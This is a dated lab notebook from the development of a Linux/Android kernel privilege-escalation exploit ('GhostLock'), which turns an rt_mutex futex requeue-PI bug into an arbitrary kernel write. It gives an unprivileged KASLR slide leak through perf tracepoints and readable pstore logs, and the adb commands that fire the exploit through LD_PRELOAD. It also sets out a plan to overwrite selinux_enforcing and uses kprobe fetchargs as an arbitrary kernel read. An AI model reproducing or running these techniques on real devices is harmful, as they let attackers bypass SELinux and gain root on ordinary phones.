**Next-step options, in order of value, with the risk stated.**

1. *Independent slide source* (safe): any new unprivileged leak on this build
   (another sysctl/sysfs that exposes a kernel pointer, a driver ioctl that
   echoes one, a timing channel that localizes the image). The payload oracle
   (`GHOSTLOCK_PAYLOAD=1` + `GHOSTLOCK_SLIDE=<candidate>`) then confirms a
   candidate in one boot with no panic if the buffer is hit.
2. *Physical-memory route* (risky: 16-byte writes into arbitrary physical
   pages, can corrupt data): `C = PAGE_OFFSET + (phys - memstart)` at the fixed
   linear-map base. First probe (`memstart=0x80000000`, `_text_phys=0xA0009000`)
   died; the remaining combinations are `memstart ∈ {0x80000000, 0x40000000,
   0x0}` × `_text_phys ∈ {0xA0001000, 0xA0009000}`, targeting
   `selinux_enforcing` (link+0x2456200) with `P = PAGE_OFFSET+4GB` (low 32 bits
   zero → permissive). Success would make `/proc/kallsyms` readable if that
   denial is SELinux, which hands over the slide directly.
3. *Reference calibration* (safe, needs the owner): read `_text` once on a
   rooted/engineering unit of the same firmware to measure the oracle's error,
   then re-aim the prefetch rule at the true signature.

**Repo state**: `src/slide.c` carries all of the above; `tools/verify_stamp_
geometry.py` re-derives the 0x80 stamp geometry from `out/vmlinux` and fails on
drift; `tools/perf_slide.c`, `tools/perf_probe.c`, `tools/perf_ip_test.c` are
the perf experiments (kept as negative results). Device left healthy with the
matching build (`sha256sum` verified after the last push).

## 2026-11-07: the slide oracle is solved; the write lands

Two device facts, each reproduced several times.

### 1. Per-boot slide, exact, unprivileged (`tools/perf_leak.c`)

`perf_event_open(PERF_TYPE_TRACEPOINT, config=21)` (raw `sys_enter`) with
`PERF_SAMPLE_IP|PERF_SAMPLE_RAW` reports, as the sample IP, `regs->pc` that
`perf_fetch_caller_regs()` set to `CALLER_ADDR0` — the return address inside
`syscall_trace_enter`, i.e. **link 0xffffff800808c148 + slide**. id 22 is the
same call site of `syscall_trace_exit` (`+0x264`). Both ids agree to the byte on
every boot.

The shipped `kaslr_early_init` (0xffffff800a607b20) explains the value:
`offset = BIT(36) | (seed & 0x1FFFE00000)` is not used when the FDT carries no
seed; what applies is `x23 = __PHYS_OFFSET & (MIN_KIMG_ALIGN-1)` with
`MIN_KIMG_ALIGN = SZ_2M` (head.S:132). So the displacement is a **sub-2MB
physical misalignment**, not a 2MB-aligned virtual KASLR offset. Observed on
device: `0x80000 0xe8000 0x108000 0x110000 0x118000 0x120000 0x148000 0x158000
0x160000 0x1d8000 0x1f0000 0x28000` — all multiples of 0x1000, none of 0x200000.

Consequence: every slide ever swept in this document (`0x80000 … 0x1580000` on
a 2MB grid, and every "oracle candidate" in the 2MB-aligned vmalloc scan) was
structurally incapable of being right. The perf delta is exact and cheap.

`/sys/fs/pstore/console-ramoops-0` is readable by `shell` and holds the last
boot's full kernel log, **including `Kernel Offset: 0x… from
0xffffff8008000000`** and the oops. Every perf-derived slide above was
cross-checked against that line; all matched.

### 2. The erase executes and honours C — proof

`GHOSTLOCK_PAYLOAD=1 GHOSTLOCK_C=<read-only VA> GHOSTLOCK_SLIDE=<perf>` makes
the fire die at the first W1 store:

```
Unable to handle kernel write to read-only memory at virtual address ffffff80080a8000
pc : rb_erase_cached+0x80            lr : rt_mutex_adjust_prio_chain+0x330
Call trace: rb_erase_cached → rt_mutex_adjust_pi → __sched_setscheduler
            → __arm64_sys_sched_setattr
```

`rb_erase_cached+0x80` is `str x10,[x8]` = `*C = P`; `x8` is exactly the C
passed in, `x10` is exactly P. This is the upstream GhostLock simple-path write
firing on device at a caller-chosen address. `GHOSTLOCK_POISON=1` likewise dies
in `_raw_spin_trylock(lock=0xdead0000)` from `rt_mutex_adjust_prio_chain`, which
proves the stamped `waiter->lock` is what the walk reads.

### 3. Why the boot_id readback still reads the stock UUID

`proc_do_uuid()` does `if (!uuid[8]) generate_random_uuid(uuid)` and then
`%pU`-formats the 16-byte `sysctl_bootid` buffer. W1 writes exactly 8 bytes at
`&sysctl_bootid`; byte 8 is untouched, so nothing regenerates *if* the stock
byte 8 was nonzero — it is, and the readback still shows the stock text.

The remaining defect is in the payload geometry, not the primitive: with
`P = mirror`, the second store `*(u64 *)(P+8) = C` (the `__rb_change_child`
branch at `rb_erase_cached+0x80`'s sibling) lands in the **mirror page**, and
`mirror+8` is the fake lock's own `waiters.rb_root.rb_node`, so the
`rt_mutex_enqueue()` that follows step [7] walks a bogus tree and panics
(`schedule+0x74`, `remove_waiter`, `_raw_spin_trylock(lock=5)` all observed).
Fix direction: give the payload a P on a page that is *not* the mirror lock
(e.g. mirror ± 0x200000 inside the same symbol-free `.bss` gap) so W2 is inert,
then re-run the readback.

### Commands that produced all of the above

```sh
# exact slide for this boot (no root, read-only)
adb shell /data/local/tmp/perf_leak 200 | grep '^IP id=2[12]'
#   slide = ip - 0xffffff800808c148  (id 21), ip - 0xffffff800808c264 (id 22)
# cross-check against the kernel's own line for the *previous* boot:
adb shell cat /sys/fs/pstore/console-ramoops-0 | grep 'Kernel Offset'
# fire
adb shell 'cd /data/local/tmp && GHOSTLOCK_PAYLOAD=1 GHOSTLOCK_SLIDE=<slide> \
           LD_PRELOAD=/data/local/tmp/preload.so id'
```

Build note: `make preload` is timestamp-driven and will silently skip after a
`touch`-less rsync; force it (`touch src/slide.c`) and compare `sha256sum` on
device with the build before interpreting any run.

## 2026-11-07 (second session): the gap->fire window, and the erase is
## reached but the payload never writes

All numbers below are from the device (android-lab, z3q on adb), build
`z3q-4.19.113`, one fire per boot unless stated.

### Measured

- `GHOSTLOCK_POISON=1` (q[7] = 0xdead0000, i.e. `waiter->lock`) faults
  **4/4** at `0x00000000dead0000`, `x0 = 0xdead0000`, `sp = ffffff8018e3bca0`.
  The stamp is landing and the walk reads it at step [5].
- `GHOSTLOCK_POISON_P=1` (q[0] = q[3] = 0xdead0000, q[1] = 0, q[2] = C)
  instead faults at `rb_erase_cached+0x20` on a node whose `rb_right` is a
  stack-canary-looking value, i.e. that run's walked node was NOT the
  stamped one.
- `GHOSTLOCK_P=0` with `C = random_table[8].data` **proves the erase runs**:
  `pc = rt_mutex_adjust_prio_chain+0x35c`, `lr = +0x330`,
  `x1 = ffffff800be98010` (exactly `mirror+0x10`, the waiters root) and
  `x0 = ffffff8018a0bce0` (the stack `rt_waiter`). With `P = 0`,
  `__rb_change_child` takes the `parent == 0` branch and writes
  `root->rb_node = C`, which is what the following `rt_mutex_enqueue`
  then walks into garbage — so `P = 0` is an invalid payload, not a bug in
  the erase.
- `GHOSTLOCK_POISON_TASK=1` (q[6] = 0xdead0000) kills the boot from inside
  `sched_setattr`, i.e. the walk reaches step [9] — but [9] is reachable
  with the erase skipped, so it does not discriminate.
- With the real payload (`P = mirror - 0x200000`, `C = &sysctl_bootid` or
  `C = random_table[8].data`) across **8 boots x 2 fires** and a further
  ~8 single fires: `post-fire boot_id` equals the boot's own UUID every
  time, no `CHILD CONFIRMED`, no `READBACK CHANGED`.

### The contradiction to resolve next

For a run to write, step [7] must evaluate
`RB_EMPTY_NODE(&waiter->tree_entry)` false — it compares
`waiter->tree_entry.__rb_parent_color` with `&waiter->tree_entry`. The
stamp puts q[0] (`payload_p`) there, which cannot equal the stack address,
so the erase must run — and the `P = 0` run shows it does run when the
stamped waiter is the walked one. Yet every payload run behaves as if the
erase was skipped while the same geometry with q[7] poisoned reliably
faults at [5]. Either the walked waiter differs between the two
configurations (stamp landing is not the variable — q[7] is the only
difference), or `payload_p` / `C` is not what the walk sees.

Concrete next probes:
1. Set q[7] = `mirror` AND q[0] = 0xdead0000 (i.e. keep the real lock
   value but make the erase fault at the `__rb_change_child` read of
   `*(P+0x10)`), and read `x0`/`x1` from the oops. If it faults at
   `0xdead0010`, the erase ran with the payload geometry and the defect is
   in `C`. If it faults at `rb_erase_cached+0x20` instead, the walked node
   is not the stamped one in that configuration.
2. Verify at runtime that `sysctl_bootid` really is at
   `link + slide`: write `P` into `random_table[8].data` with
   `P = &('boot_id' string)` and read the UUID. If the text does not
   change, the .data slot (and therefore every `C` riding `slide`) is
   mis-located.
3. Add a third observable that does not depend on sysctl at all — e.g.
   `C` = a `file_operations` pointer of a proc entry opened before the
   fire — so the write can be confirmed without `proc_do_uuid` semantics.

### Fixed this session

- The freeze->fire gap was 2 ms (`atomic_store(hold); usleep(2000)`). The
  stamped region is live kernel stack: an EL0 IRQ entry from the waiter
  task (`sp_el0` current, pt_regs at the stack top, handler frames below)
  overwrites it. The consumer now waits on `slide_stamp_halted` (set by
  the stamper right after its last `setsockopt` returns) and fires
  immediately, so the gap is microseconds.
- `aarch64` oops register dumps read `current` from `sp_el0`; the
  `schedule+0x74` `x19 == 0` crashes after a fire are secondary
  corruption from step [9]'s `wake_up_process(waiter->task)`, not the
  gadget.

### Tooling

- `tools/fire_once.sh` (lab host): reboot, derive the slide from
  `perf_leak` id=21, fire, compare `boot_id`, stop on change. The parked
  child never exits by design, so every adb call must be wrapped in
  `timeout` and the fire's stdio redirected to `/dev/null`; otherwise the
  adb shell pipe stays open forever.
- `tools/fire_loop.sh` (lab host): retry harness with slide re-derivation
  per boot.

### Addendum (same session): the walked `rt_waiter` is sometimes not the
### stamped one, and its depth looks wrong by ~0xf0

Read-only-C fire (`GHOSTLOCK_PAYLOAD=1 GHOSTLOCK_C=_text+slide`, i.e.
`0xffffff8008188000` at slide `0x108000`), full oops:

```
Unable to handle kernel NULL pointer dereference at virtual address 0x5
pc : _raw_spin_trylock+0x1c   lr : rt_mutex_adjust_prio_chain+0x2d4
sp : ffffff80158fb9a0         x19: ffffffc13dbfdb80   (task)
x21: 0x0000000000000005       x25: ffffff80158f3ce0   (the rt_waiter)
```

- `+0x2d0` is `bl _raw_spin_trylock` with `x0 = x21 = next_lock =
  waiter->lock`; the three-instruction sequence `ldr x8,[x25,#0x38];
  cmp x21,x8` is the step-[3] chain check, so `x25` really is the walked
  `rt_mutex_waiter` and its `lock` field is **5**, not the planted mirror.
- No write to the read-only C happened, so step [7] was never reached in
  this run — consistent with every payload run.
- `x25 = 0xffffff80158f3ce0` lies 0x320 below the plausible 16 KiB stack
  top of `0xffffff80158f4000`, while the setsockopt overlay only covers
  `[SP0-0x230, SP0-0x128)`. If that is the waiter's real depth, the
  overlay cannot reach it at all. The `GHOSTLOCK_POISON` runs (waiter
  `lock == 0xdead0000`) are the counter-example, so the walked waiter's
  depth is not stable across runs.
- Therefore the next thing to measure is not the payload but
  **`task->pi_blocked_on`'s target and its offset from the waiter task's
  stack top**, in both a POISON run and a plain payload run. If they
  differ, the requeue leaves different waiters dangling depending on
  which side wins the race, and the overlay offset must be chosen per
  case (or the choreography must pin the winner).

A quick way to get the stack top in the oops: the registering thread's
`task->stack` is printed as `stack limit` and is garbage in these crashes
because `task_struct` is already corrupted by the time of the dump — use
`x19` + a separate read of `/proc/<pid>/task/<tid>/stat` is not enough;
prefer a probe that faults *before* touching the task.

### Addendum 2: same waiter slot, stamp present in poison runs only

Register comparison, same slide family:

| run | `x25` (walked `rt_waiter`) | stack top | `waiter->lock` |
| --- | --- | --- | --- |
| `GHOSTLOCK_POISON=1` | `ffffff8017b43ce0` | `...43*000` | `0xdead0000` (planted) |
| payload, `C=_text+slide` | `ffffff80158f3ce0` | `...f4000` | `0x5` (kernel residue) |

Both waiters sit exactly `0x320` below their stack top (low bits `ce0`
under a `0x4000`-aligned top), so the frame is deterministic and the
overlay's effective `gsr` is at `SP0-0x420`, not the `SP0-0x230` the
header comment claims. The walked slot is the same in both cases, yet the
planted value is only visible in the poison run; in the payload run the
slot still holds kernel residue (`lock == 5`, which is the consumer's
`sched_nice` value, not an `rt_mutex_waiter` field).

That is the whole remaining defect: **the stamp's landing is
run-dependent**, not geometry-dependent. Until that is explained, no
payload — `boot_id` buffer, `random_table[8].data`, or read-only C — can
work, because the walk reads the real (or stale) lock instead of the
mirror. Next measurement: instrument `slide_stamp_once()` to prove the
`setsockopt` copies on every call in a failing run (e.g. poison `lock`
*and* keep a second planted sentinel elsewhere in the same 264 bytes, then
see which of the two the walk observes).

## 2026-11-07 (third pass): upstream choreography port and the presence paradox

### Upstream reference (now on disk)

`~/Development/s20u-ghostlock/CVE-2026-43499-root-KernelSU/src/slide.c` is the
reference this port derives from. Two structural differences were found and
the second is now implemented:

1. Upstream stamps with `pselect` fd_sets; z3q uses the
   setsockopt-MCAST copy (pselect cannot reach the waiter here).
2. Upstream wakes the waiter with **SIGALRM** (`pthread_kill` 50 ms after
   the requeue) and then releases the chain with `FUTEX_UNLOCK_PI`; this
   port instead relied on the waiter's own 50 ms futex timeout and kept
   the chain locked. The signal return path
   (`handle_early_requeue_pi_wakeup` → `signal_pending` → `-ERESTARTNOINTR`)
   is the path the upstream relies on, so the signal choreography was
   ported (`scripts`: `usleep(50000); pthread_kill(waiter, SIGALRM)`, long
   futex timeout, unlock chain, `signal(SIGALRM, SIG_DFL)` before the
   overlay). On device the waiter still reports `errno=110` (ETIMEDOUT, not
   EINTR), and the fire result is unchanged: `boot_id` stays stock.

### Self-fire experiment (`GHOSTLOCK_SELF_FIRE=1`)

The waiter thread triggers `sched_setattr` on itself immediately after its
last `setsockopt`, removing every cross-thread window. Result: oops at
`_raw_spin_trylock` ← `rt_mutex_adjust_prio_chain+0x2d4`, `x25` =
`…43ce0`, **`waiter->lock == 1`**. The syscall's own frames overwrite the
stamped region before the walk reads it, so this route is worse, not
better. Kept behind the env knob.

### The presence paradox (unresolved)

- `GHOSTLOCK_POISON=1` (q[7]=`0xdead0000`): 5/5, fault at `0xdead0000`.
- `GHOSTLOCK_LOCK=<init_task+slide>` (new knob, page starts nonzero): 4/4
  the walk spins at step [5], i.e. it *did* read the planted q[7].
- `GHOSTLOCK_POISON_P=1` (q[0]=q[3]=`0xdead0000`, q[7] left as the mirror),
  `GHOSTLOCK_C=dead0000`, and every plain payload run: the first oops is
  instead at `_raw_spin_trylock` with `waiter->lock == 5`, i.e. that run's
  walk did **not** see the stamp at all.

So the stamp's presence correlates with q[7] being a wild value, which has
no kernel-side mechanism: the only instruction that reads anything before
step [5] is the q[7] compare at step [3]. One of the two observations must
be misattributed; the next step is to run the LOCK probe and the payload
probe in the *same* boot with the same q[7], which the current knobs now
allow (`GHOSTLOCK_LOCK` and `GHOSTLOCK_PAYLOAD` are independent).

### Readback alternatives tried

- `pid_max` (symbol `ffffff800ac3d668`) is shell-readable, unlike
  `panic_on_oops` (permission denied). The in-flight poller shell died with
  the boot before writing `/data/local/tmp/pm.txt`, so no datum yet.

### Static checks done this pass (all consistent with the erase being reached)

- `rb_erase_cached` has exactly three call sites in
  `rt_mutex_adjust_prio_chain`; `lr=…+0x330` is the step-[7] one.
- step [6] is `cmp x21,x23` (orig_lock, NULL from `rt_mutex_adjust_pi`) then
  `owner(lock) & ~1 == top_task`; neither can fire for the all-zero mirror.
- the `requeue` flag (w28) is cleared only when `waiter->prio == task->prio`
  (130 vs 125 here) and `detect_deadlock` is on, so the requeue branch with
  the dequeue is taken.

### Addendum 3: independent sysctl write oracle also shows no write

`pid_max` (`ffffff800ac3d668`, shell-readable, unlike `panic_on_oops`)
was used as a second, boot_id-independent oracle: `GHOSTLOCK_C = pid_max+slide`
with the normal payload. The in-process readback right after the fire logs
`slide post-fire pid_max=32768` — **unchanged** (baseline 32768). So the
negative result is not a `proc_do_uuid` artifact: no store lands at any
chosen C (boot_id buffer, its ctl_table .data slot, `pid_max`, runtime
`_text`, or the unmapped `0xdead0000`).

Given that, the contradiction to resolve is now precisely:
`RB_EMPTY_NODE(&waiter->tree_entry)` must be true at step [7] in these
runs, i.e. `[waiter] == waiter` at walk time, even though the same
overlay's q[7] is demonstrably read (`GHOSTLOCK_LOCK` spin, `POISON` fault).
A contiguous `copy_from_user` cannot produce that; either the walked
`pi_blocked_on` differs from the stamped frame despite identical low bits
(`…ce0`), or something rewrites `[waiter]` with `RB_CLEAR_NODE` between the
last `setsockopt` and the walk.

The signal-based upstream choreography was tried and reverted: on this
build the waiter either returned `ETIMEDOUT` anyway or never returned, and
the fire result was unchanged. The timeout choreography (`errno=110`) is
the one that consistently produces the log sequence above.

### Addendum 4: classification of four fires at C=0xdead0000, and the q[1] probe

`tools/classify_fire.sh` fires four boots with `GHOSTLOCK_C=dead0000` and
classifies the first oops: **no run produced the erase signature** — two
died at `AT VIRTUAL ADDRESS 0000000000000005` (step [5] with
`waiter->lock == 5`, i.e. the walk did not see the overlay) and two at
`0000000000000048` (`schedule+0x74`, `current == NULL`).

A coverage probe `GHOSTLOCK_POISON_R` (q[1] = `0xdead0000`) was added: with
the stamp landed and the erase reached, `rb_erase_cached+0x20` must fault
at exactly `0xdead0010`. The single run executed faulted at `0x5` instead
(overlay not seen), so the probe is still unexercised.

The `lock == 5` value is the consumer's `sched_nice` (5), which lives in the
`sched_attr` copy on the *consumer's* kernel stack — the strongest hint so
far that the walked `pi_blocked_on` in those runs points at a frame that
is not the stamped futex frame, despite the low bits of `x25` matching
(`…ce0`) in every captured oops.

### Addendum 5: slide cross-check, and the erase is skipped in every
### classified fire

Independent cross-check of the address math on the boot that crashed during
`classify_r.sh` r4: the perf oracle gave `slide=58000`, and the oops in
`/sys/fs/pstore/console-ramoops-0` for that same boot carries
`Kernel Offset: 0x58000 from 0xffffff8008000000`. So `link + perf_delta`
is the runtime VA for data as well as text, and `C = sysctl_bootid + slide`
(and `pid_max + slide`) are the intended addresses.

`classify_r.sh` (four boots, q[1] = `0xdead0000`, q[7] = mirror) produced
none of the erase signatures: one boot died at `0x5` (step [5],
`waiter->lock == 5`) and three at `0x48` (`schedule+0x74`, `current == NULL`).
Had the overlay been read, `rb_erase_cached+0x1c` would have taken the
two-children branch and faulted at `0xdead0010`.

Net result of the session: the overlay is demonstrably read at step [5]
when q[7] is a wild value (`POISON` 5/5, `GHOSTLOCK_LOCK=init_task` 4/4
spin), yet every fire that gets past [5] behaves as if
`RB_EMPTY_NODE(&waiter->tree_entry)` were true, so `rb_erase_cached` never
runs and no store lands at any C. The two facts cannot both follow from one
`copy_from_user` into one frame; resolving which of them is misattributed
is the gating problem for the whole chain.

### Addendum 6: no-freeze and the remaining contradiction

`GHOSTLOCK_NOFREEZE=1` (consumer fires without halting the stamper, so the
node is re-planted continuously) was fired at `C = pid_max+slide`: the log
shows `post-fire pid_max=32768` (unchanged) and the boot died at
`schedule+0x74` (`AT VIRTUAL ADDRESS 0x48`). Continuous re-stamping does
not produce the store either, so a one-shot `RB_CLEAR_NODE` after the
stamp is not the explanation, or the walk is not on the stamped waiter at
all.

Summary of every knob tried this session, all negative for the store:
timeout vs SIGALRM choreography; frozen vs continuous stamping; fire from
the consumer vs self-fire; `C` = `sysctl_bootid` buffer, `random_table[8]
.data`, `pid_max`, runtime `_text`, unmapped `0xdead0000`; `P` = mirror,
`payload_p`, `0`, `0xdead0000`; probe reads of `waiter->lock` with
`0xdead0000` (hits) and `init_task` (spins).

The one thing that must be true for progress: establish, from inside the
kernel, the identity of `task->pi_blocked_on` at walk time and the value of
`[waiter]`. No unprivileged channel does that on this device; a rooted
4.19 testbed (kprobe on `rt_mutex_adjust_prio_chain`) or a QEMU 4.19
harness is the concrete next step.

### Addendum 7: shrinking the fire delay changes nothing

`usleep(10000)` before the freeze was reduced to `usleep(200)` (the 64
pre-stamps already carry k, so nothing needs to settle). Fire at
`C = pid_max+slide`: `post-fire pid_max=32768` again, `ret=0`, and the
first oops afterwards is at `0x5` in a different tid. So neither the
12 ms nor the ~0.2 ms gap produces the store; the clean `ret=0` with no
store is what almost every fire looks like now.

### Addendum 8 (decisive): the walk reaches step [9] on the mirror, yet
### step [7] erases nothing

Unique discriminator: fire with `GHOSTLOCK_POISON_TASK=1` (q[6] =
`0xdead0000`) **and** `GHOSTLOCK_C=dead0000`. Two outcomes are then
mutually exclusive and both are visible in the first oops:

* erase ran  → the W1 store to `0xdead0000` faults inside `rb_erase_cached`;
* erase skipped → the walk proceeds to step [9] and
  `wake_up_process(0xdead0000)` faults at `0xdead0000 + offsetof(pi_lock)`.

Result: `Unable to handle kernel paging request at virtual address
00000000DEAD08C8`, i.e. **step [9] on the unowned lock (the mirror — which
means the q[7] plant was read) and no store at C**. `0x8c8` is
`task_struct::pi_lock`, consistent with `pi_blocked_on` at `0x8f8`.

So in one and the same walk the overlay's q[7] is demonstrably the lock
used, while `RB_EMPTY_NODE(&waiter->tree_entry)` still evaluates true, so
`rb_erase_cached` is skipped. Since `x25` is not reloaded between steps [5]
and [7] on the success path (only the `retry` path reloads it from
`[x19,#0x8f8]`), and since a single `copy_from_user` cannot write q[7] but
not q[0], the only remaining explanation is that `[waiter]` is rewritten
with `RB_CLEAR_NODE` (`node->__rb_parent_color = node`) between the last
`setsockopt` and the walk. The only in-tree writer is
`rt_mutex_dequeue()`; no call site for it in the requeue/cleanup paths is
known to run after the waiter has returned from `futex_wait_requeue_pi`.
That call site is the thing to find next (kprobe on `rt_mutex_dequeue`,
`remove_waiter`, `rt_mutex_cleanup_proxy_lock` in a rooted 4.19 testbed).

## 2026-11-07 (testbed): rooted 4.19.191 GSI with kprobes and arbitrary reads

The lab's `R9PTB11EYLW` (TrebleDroid GSI) runs **4.19.191** and `adb root`
gives uid 0. It is the instrumented 4.19 testbed this blocker needs:

- `tracefs` is writable at `/sys/kernel/tracing`; `kprobe_events` exists.
  Note `tracing_on` is 0 after boot and an enabled kprobe must be disabled
  (`echo 0 > events/kprobes/<e>/enable`) before `echo > kprobe_events`,
  otherwise the clear fails with `Device or resource busy`.
- kprobe **fetchargs support `@ADDR`**, i.e. an arbitrary kernel read:
  `p:scr __arm64_sys_getuid v=@0xffffff8009c01090:u64` prints 8 bytes of
  kernel memory per firing. This is how data symbols can be found even
  though `CONFIG_KALLSYMS_ALL` is off here (only text symbols in
  `/proc/kallsyms`).
- Zero pages for the fake lock/payload were located with that read:
  `0xffffff8009c00000` and `0xffffff800c000000` at the boot where
  `__arm64_sys_getuid == 0xffffff80080ce51c` (kernel VAs slide per boot;
  the offset from that symbol is `0x1b31ae4`).
- Live `task_struct` pointers can be captured per boot from a
  `finish_task_switch` probe (`t=%x0`), which is what step [9] needs to
  avoid a bogus `wake_up_process`.

The exploit itself runs on the testbed (`LD_PRELOAD` under `adb root`;
its log goes to `/sdcard/Download/log_*.txt`, not `/data/local/tmp`).
With `GHOSTLOCK_NOKALLSYMS=1` (new) it takes the forced-slide/race path,
`GHOSTLOCK_SLIDE_ONLY=1` (new) parks it after the slide race so the
target-specific stages never run, and `GHOSTLOCK_TASK`/`GHOSTLOCK_Q0`
(new) let every planted address be supplied literally.

First run (LOCK=`0xffffff8009c02090`, P=`0xffffff8009c00090`,
C=`0xffffff8009c01090`, TASK=a real task): the choreography reproduces
(requeue EDEADLK, waiter ETIMEDOUT, stamp built with the override values),
then the fire **panics inside `sched_setattr`** with no `post-fire` line —
on this kernel the overlay almost certainly lands at a different
`gsr -> waiter` offset than the z3q's `0x80`, so the walk reads the real
lock and dies in step [10]/[11].

Next: calibrate `GHOSTLOCK_OFF` for the GSI kernel (sweep with
`GHOSTLOCK_POISON` and look for the `0xdead0000` fault), then instrument
`remove_waiter` (`lock=%x0 waiter=%x1 node=+0(%x1):u64`) and
`rt_mutex_adjust_prio_chain` (`orig=%x2 next=%x3`) to see, in one 4.19
kernel with full visibility, whether the node is cleared after the stamp
and by whom. Tooling committed: `tools/tb_idle.sh`, `tools/tb_run.sh`,
`tools/tb_full.sh`, `tools/tb_probe_test.sh`.

### Testbed addendum: the walk-entry probe and the geometry problem

`tools/tb_walk.sh` plants one kprobe with nested fetchargs, which the
kernel accepts:

```
p:apc rt_mutex_adjust_prio_chain task=%x0 next=%x3 orig=%x2 \
  pbo=+0x8f8(%x0):u64 pc=+0(+0x8f8(%x0)):u64 lk=+0x38(+0x8f8(%x0)):u64 \
  pr=+0x40(+0x8f8(%x0)):u32
```

`pbo` is `task->pi_blocked_on`, `pc` its `tree_entry.__rb_parent_color`,
`lk` its `lock`. One firing settles the whole question (is `lk` the planted
mirror, is `pc` the plant or the self-pointer).

On the GSI kernel the fire with the z3q geometry (offset 0x80, mirror at a
verified-zero page `0xffffff8009c00000+0x2000`, P at `+0x0`, C at
`+0x1000`, q6 a live task) **wedges the consumer in the kernel** (the
exploit log ends at `sched_setattr pre`, load average climbs, and the
device eventually reboots). That is consistent with the stamp landing on a
*different* qword than `q[7]` (so `waiter->lock` becomes a mapped nonzero
value and step [5] spins), i.e. the `gsr -> waiter` offset differs from
z3q's `0x80` on this kernel. So the overlay itself works there; only the
calibration is missing.

Practical notes for the next testbed session:
- `echo 0 > tracing_on` before reading `trace`, and read it via `dd`/`tail`
  rather than `grep` (reads raced with the spinning walker).
- set `panic_on_oops=0` (it did not stop the eventual reboot — a watchdog
  or the wedged task did).
- the exploited task spins with preemption off, so prefer one kprobe with
  a filter (`lk == <LOCK>`) to keep the buffer small, and expect the
  device to need a reboot per attempt.
- `adb root` must be redone after every reboot; `kptr_restrict` resets to 2.

### Testbed: safe sentinel calibration (in progress)

New knobs in `src/slide.c`:
- `GHOSTLOCK_SENTINEL=1` — q[0..9] = `0xdead0000+i` (unmapped; the walk
  faults, needs `panic_on_oops=0`).
- `GHOSTLOCK_ZBASE=<hex>` — q[i] = `ZBASE + 0x1000*(i+1)`, i.e. every
  waiter field becomes its own **verified-zero page**. The walk then
  dereferences only mapped zeros (trylock succeeds, `rb_erase` reads
  zeros, the step-[9] task looks TASK_RUNNING), so it should *complete*
  and leave the apc trace readable. The page offset of `pc`/`lk` then
  identifies exactly which qword landed on `tree_entry.__rb_parent_color`
  and on `lock`, which gives the `gsr -> waiter` offset `X` directly:
  `X = 0x80 + 8*((pc - ZBASE)/0x1000 - 1)` (and the same for `lk` must
  agree with `+0x38`).

On the GSI kernel eleven consecutive pages from `__arm64_sys_getuid +
0x1b31ae4 + 0x1000` read as zero, so the mode is usable, but the run
still ended with the shell unresponsive and the device rebooting before
the trace could be read. Next: read the trace from the *adbd* side with
tracing already off (the in-script read races the wedged walker), or
write the trace to a file via a separate reader process before firing.

### Addendum 9: double fire — the node is (re)cleared after our stamp

`GHOSTLOCK_DOUBLE=1` (new) fires twice. After the first fire the consumer
releases `slide_stamp_hold`, waits 3 ms, re-freezes and fires again on the
same tid, so if the kernel cleared `tree_entry.__rb_parent_color` after the
first stamp, the second plant restores it and the second walk must erase.

Observed, first fire of the run:

```
stamp q0=ffffff800bc00000 q1=0000000000000000 q2=ffffff800b2eacec \
      q6=ffffff800c000008 q7=ffffff800be00000 q8=0x82
stamp C=...be00000 leak_p=...accd988 bootid_data=...accd998
consumer sched_setattr pre tid=4755
post-fire pid_max=32768            <- no store
```

The concurrency-aware interpretation is the important part:

1. **We observe the stamp present at walk entry, after the walk.** If a
   stamp were lost to the cross-CPU freeze race, the *next* walk (the
   parent's sendmsg/exit path or the second fire) would still find
   `lock == mirror` most of the time and erase. It never does across
   dozens of runs, so this is not a lost-window artifact.
2. **The stamp cannot be intact at step [7].** `q0 = 0xffffff800bc00000`
   is not the node's own address (`0xffffffc0...`), so
   `RB_EMPTY_NODE(&waiter->tree_entry)` must be false for the stamped
   value; and `x25` (the walked waiter) is not reloaded between [5] and
   [7] on the success path.
3. Therefore, between the last `setsockopt` and the erase, the kernel
   writes `node->__rb_parent_color = node` over our plant. The only
   in-tree writer at that offset is `rt_mutex_dequeue()` →
   `rb_erase_cached()` → `RB_CLEAR_NODE()`; `rb_link_node` (the enqueue)
   would also clear the two children, but not q0.

Consequence for the chain: the **write target `C = q[2]` is read at step
[7] (so it can be any address we choose), but the W1/W2 stores only happen
for a node whose parent-color word the kernel did not clear after our
last stamp**. Choosing "fire as late as possible" is already done (the
second fire re-plants 3000 us before the walk); the residual window is
the syscall entry itself. The next experiment on the rooted 4.19 testbed
is to re-plant the waiter *from inside the walker's context* — e.g. set
`waiter->tree_entry` through `/dev/mem`-equivalent (no such node here) or Greybus — 
which this device does not allow from EL0.

## 2026-11-09: testbed reaches the kernel side

Working from the rooted 4.19.191 GSI (`R9PTB11EYLW`), the whole choreography now
runs there under instrumentation, and the kernel side of the race is visible:

```
id-3494 [000] 95.771114: sp: rt_mutex_start_proxy_lock lock=0xffffffc09fbd7e10 waiter=0xffffffc04447fcc8
id-3494 [000] 95.771129: rmw: remove_waiter lock=0xffffffc09fbd7e10 waiter=0xffffffc04447fcc8 node=1
```

- The requeue's `start_proxy_lock` enqueues our waiter (node `parent_color == 1`,
  i.e. a black root), `remove_waiter` immediately dequeues it again, and **no
  further `remove_waiter` / `rt_mutex_cleanup_proxy_lock` call ever touches
  that waiter** in the following seconds (the waiter's own return path takes
  `handle_early_requeue_pi_wakeup`'s early exit, so cleanup never runs).
  So on this kernel nothing dequeues the node *after* the choreography —
  whatever clears `[waiter]` between the stamp and the walk, if anything,
  is not `remove_waiter`.
- `GHOSTLOCK_NOFIRE=1` (new) keeps the stamped waiter parked without walking
  it, which makes the trace readable without wedging the device; the parked
  process's kernel stack stays readable through the kprobe `@ADDR` primitive.
- `__arch_copy_from_user` cannot be probed (`-EINVAL`, uaccess helpers are
  nokprobe), so the setsockopt copy destination cannot be captured directly.
  The setsockopt frame *is* visible in the parked waiter's stack
  (`optname=46`, `optlen=264` appear around the frame), but the 264-byte
  `greqs` copy is not intact at any offset tried so far, and a lone
  `0xffffff8009c02090` match is not conclusive because that address is a real
  `.bss` address the kernel may legitimately reference.
- On the S20, the last double-fire run's pstore shows the process dying in
  `schedule+0x74` with `current == NULL` (pid 4755), i.e. the same secondary
  corruption previously seen after step [9], not a W1 store fault.

Open items, in order:
1. Find the `gsr -> waiter` offset on the testbed (probe `do_ip_setsockopt`
   at an address *inside* the function past the copy and read `%sp`, or scan
   the parked stack for the 128-byte zero prefix of the buffer followed by
   the full q0..q9 sequence — four consecutive sentinel values, not one).
